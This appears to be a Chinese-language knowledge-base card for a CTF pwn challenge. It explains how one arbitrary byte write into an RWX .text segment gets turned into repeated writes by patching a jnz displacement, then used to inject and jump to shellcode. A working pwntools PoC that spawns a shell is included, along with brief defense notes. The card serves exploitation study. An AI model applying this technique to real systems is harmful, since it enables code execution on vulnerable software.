---
id: ctf-pwn-rwx-text-single-byte-arbitrary-write-patch-jnz-loop-shellcode
title: 单次任意字节写 + .text 段 RWX：把 jnz 的位移字节改成回跳 main 实现循环写入，写 shellcode 后再改位移跳过去
type: scenario
domain: ctf
path: ctf/pwn
technique: rwx-text-single-byte-write-patch-jnz-loop-shellcode
tags:
- ctf
- pwn
- arbitrary-write
- rwx
- self-modifying
- patch
- shellcode
- amd64
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-19'
verification:
  verified_by: V1385
  verified_at: '2026-12-19T12:47:15+08:00'
  notes: 已对照原文反汇编与 exp 核对 0x400768 位移 137/39、shell 0x400790 与 RWX 结论一致；卡内无题名/平台名；dedup 仅命中自身；未实机复现
url: /docs/ctf/pwn/ctf-pwn-rwx-text-single-byte-arbitrary-write-patch-jnz-loop-shellcode/
draft: false
kb_aliases:
- text 段可写 patch
- 单次任意写变循环写
- 改 jnz 位移跳回 main
- RWX text 打 patch 做题
- 任意字节写 shellcode 到 text
---

## 一句话结论

程序只给一次「往任意地址写一个字节」的机会（`scanf("%llx %d", &addr, &val)` 后 `*addr = (char)val`），但 `.text` 段是 **rwxp**：先把 `main` 里 `jnz short` 的位移字节改成回跳 `main` 开头的值（如 0x89）来实现无限次写，逐字节把 shellcode 写进 `.text`（如 0x400790），再把 jnz 位移改成跳向 shellcode 的值（0x27）就拿到 shell——把「一次写」变成「任意多次写」。

## 原理

- 主逻辑：`v5 = scanf("%llx %d", &v6, &v4); *v6 = v4;`（实际汇编 `mov rax,[rbp-10h]; mov edx,[rbp-18h]; mov [rax],dl` —— 写 **1 个字节**）；随后 `if (v4 == 255) puts("No flag")` 然后 jnz 跳 `loc_400773` 返回，程序只跑一轮。
- `vmmap` 显示 0x400000–0x401000 权限 **rwxp**（text 可写）→ 能改自己的代码。
- Patch 1（循环）：`0x400767 jnz short loc_400773`，操作数在 0x400768，是 rel8 位移。把 0x400768 写成 137（0x89 = -119）→ 条件跳转目标 = 0x400769 + 0x89 = main 开头 → 每次输入非 255 都会回到 main，可以反复写。
- Patch 2（写 shellcode）：用循环把 `asm(shellcraft.sh())` 逐字节写到 0x400790（main 之后的可执行空位）。
- Patch 3（跳 shellcode）：把 0x400768 写成 39（0x27）→ 0x400769 + 0x27 = 0x400790 → 执行 shellcode。
- 为什么可行：可写代码段 + 单字节任意写足以自修改；位移字节是 1 字节，正好一次写入。

## 触发条件

- 程序提供任意地址单字节写（通常一次机会）。
- `.text` 段可写（RWX / 未开 NX 的代码段）。
- 有 rel8 条件跳转可改位移来回跳；有可执行空位放 shellcode（或直接改逻辑）。

## 利用步骤

1. `vmmap` 确认 text 是 rwxp；反汇编找 `jnz` 在 0x400767，操作数地址 0x400768。
2. 第一次：`0x400768` ← 137（回跳到 main：0x400769-119=main 起始）。
3. 循环 `write(0x400790+i, shellcode[i])` 写完整段 shellcode。
4. 最后 `0x400768` ← 39 → `0x400769+0x27 = 0x400790` → shellcode 执行。
5. `interactive()`。

## PoC

```python
from pwn import *
p = process("./chall")
shell = 0x400790
p.recvuntil(b"Where What?")
p.sendline(b"0x400768"); p.sendline(b"137")          # jnz 位移 -> main

shellcode = asm(shellcraft.sh())
for i, b in enumerate(shellcode):
    p.recvuntil(b"Where What?")
    p.sendline(str(hex(shell + i)).encode())
    p.sendline(str(b).encode())

p.recvuntil(b"Where What?")
p.sendline(b"0x400768"); p.sendline(b"39")            # jnz 位移 -> shellcode
p.interactive()
```

## 变体与关联

- 关联：[[ctf-pwn-proc-self-mem-rodata-string-patch]]（另一条「单字节任意写→改代码/数据」路）、[[binary-pwn-stack-32bit-gets-ret2win-backdoor]] 类。
- 变体：改的是 `jmp`/`call` 的位移、条件取反的 opcode、或把某函数首字节改成 `ret`；也可改 GOT 低字节（PIE 外）。
- 边界：text 只读（标准）则不成立；`scanf("%llx %d")` 的写长度/范围受限时另找原语；shellcode 位置需在可执行段内。

## 检测与防御

- 防御：代码段不可写（W^X）、NX/RX 段；程序不应接受「地址+值」的任意写接口。
- 检测：进程对自己 .text 段的 mprotect/写操作。
